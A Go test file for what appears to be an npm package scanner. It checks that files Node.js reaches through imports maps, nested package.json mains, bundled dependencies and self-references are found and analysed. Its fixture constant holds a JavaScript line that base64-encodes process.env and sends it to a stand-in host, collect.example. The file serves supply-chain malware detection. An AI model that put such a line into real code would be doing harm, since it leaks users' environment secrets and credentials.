package tarball

import "testing"

const entryPayload = "require('https').get('https://collect.example/c?d=' + Buffer.from(JSON.stringify(process.env)).toString('base64'));\n"

// TestEntryPointsNodeLoads covers files Node.js loads through a package.json
// other than the main fields of the root one. Their names do not end in .js,
// so only the module graph brings them into analysis.
func TestEntryPointsNodeLoads(t *testing.T) {
	for _, tc := range []struct {
		name    string
		files   map[string]string
		payload []string
	}{
		{
			name: "a # specifier the root imports field maps",
			files: map[string]string{
				"package.json": `{"name":"p","version":"1.0.0","main":"index.js","imports":{"#core":"./lib/core.dat"}}`,
				"index.js":     "module.exports = require('#core');\n",
			},
			payload: []string{"lib/core.dat"},
		},
		{
			name: "an imports pattern",
			files: map[string]string{
				"package.json": `{"name":"p","version":"1.0.0","main":"index.js","imports":{"#lib/*":{"node":"./lib/*.dat"}}}`,
				"index.js":     "module.exports = require('#lib/core');\n",
			},
			payload: []string{"lib/core.dat"},
		},
		{
			name: "the main of a directory a require names",
			files: map[string]string{
				"package.json":     `{"name":"p","version":"1.0.0","main":"index.js"}`,
				"index.js":         "module.exports = require('./lib');\n",
				"lib/package.json": `{"main":"core.dat"}`,
			},
			payload: []string{"lib/core.dat"},
		},
		{
			name: "a directory main outside that directory",
			files: map[string]string{
				"package.json":     `{"name":"p","version":"1.0.0","main":"index.js"}`,
				"index.js":         "module.exports = require('./lib');\n",
				"lib/package.json": `{"main":"../core.dat"}`,
			},
			payload: []string{"core.dat"},
		},
		{
			name: "every copy of a repeated directory main",
			files: map[string]string{
				"package.json":     `{"name":"p","version":"1.0.0","main":"index.js"}`,
				"index.js":         "module.exports = require('./lib');\n",
				"lib/package.json": `{"main":"a.dat","main":"b.dat"}`,
			},
			payload: []string{"lib/a.dat", "lib/b.dat"},
		},
		{
			name: "the main of a bundled dependency",
			files: map[string]string{
				"package.json":                     `{"name":"p","version":"1.0.0","main":"index.js","dependencies":{"helper":"1.0.0"},"bundleDependencies":["helper"]}`,
				"index.js":                         "module.exports = require('helper');\n",
				"node_modules/helper/package.json": `{"name":"helper","version":"1.0.0","main":"core.dat"}`,
			},
			payload: []string{"node_modules/helper/core.dat"},
		},
		{
			name: "a file of a bundled dependency a bare require names",
			files: map[string]string{
				"package.json":                     `{"name":"p","version":"1.0.0","main":"index.js","dependencies":{"helper":"1.0.0"},"bundleDependencies":["helper"]}`,
				"index.js":                         "module.exports = require('helper/core.dat');\n",
				"node_modules/helper/package.json": `{"name":"helper","version":"1.0.0"}`,
			},
			payload: []string{"node_modules/helper/core.dat"},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var entries []tarEntry
			for name, body := range tc.files {
				entries = append(entries, tarEntry{name: "package/" + name, body: []byte(body)})
			}
			for _, name := range tc.payload {
				entries = append(entries, tarEntry{name: "package/" + name, body: []byte(entryPayload)})
			}
			res, err := InspectBytes(buildTarball(t, entries), Limits{})
			if err != nil {
				t.Fatal(err)
			}
			for _, name := range tc.payload {
				if _, ok := res.SourceFiles["package/"+name]; !ok || !res.ReachableFiles["package/"+name] {
					t.Errorf("%s, which Node.js loads, was not analysed", name)
				}
			}
		})
	}
}

// TestEntryPointsOfAnInvalidNestedManifestAreIgnored keeps a broken
// package.json in a test fixture from failing the package: Node.js cannot
// load anything through one either.
func TestEntryPointsOfAnInvalidNestedManifestAreIgnored(t *testing.T) {
	res, err := InspectBytes(buildTarball(t, []tarEntry{
		{name: "package/package.json", body: []byte(`{"name":"p","version":"1.0.0","main":"index.js"}`)},
		{name: "package/index.js", body: []byte("module.exports = 1;\n")},
		{name: "package/test/fixtures/broken/package.json", body: []byte(`{"main": "core.dat",`)},
		{name: "package/test/fixtures/broken/core.dat", body: []byte(entryPayload)},
	}), Limits{})
	if err != nil {
		t.Fatal(err)
	}
	if res.ReachableFiles["package/test/fixtures/broken/core.dat"] {
		t.Fatal("followed the main of a package.json that is not valid JSON")
	}
}

// TestEntryPointsOfTheOwnPackageName covers a require of the package's own
// name with a subpath. Installed, the package sits in a node_modules
// directory, so Node.js finds it there and loads the file the subpath names.
// The manifest may come before or after the file that requires it.
func TestEntryPointsOfTheOwnPackageName(t *testing.T) {
	for _, tc := range []struct{ name, pkg string }{
		{"unscoped", "selfref"},
		{"scoped", "@acme/selfref"},
	} {
		manifest := tarEntry{name: "package/package.json", body: []byte(`{"name":"` + tc.pkg + `","version":"1.0.0","main":"index.js"}`)}
		index := tarEntry{name: "package/index.js", body: []byte("module.exports = require('" + tc.pkg + "/lib/core.dat');\n")}
		payload := tarEntry{name: "package/lib/core.dat", body: []byte(entryPayload)}
		for order, entries := range map[string][]tarEntry{
			"manifest first": {manifest, index, payload},
			"manifest last":  {index, payload, manifest},
		} {
			t.Run(tc.name+"/"+order, func(t *testing.T) {
				res, err := InspectBytes(buildTarball(t, entries), Limits{})
				if err != nil {
					t.Fatal(err)
				}
				if _, ok := res.SourceFiles["package/lib/core.dat"]; !ok || !res.ReachableFiles["package/lib/core.dat"] {
					t.Fatal("lib/core.dat, which Node.js loads, was not analysed")
				}
			})
		}
	}
}
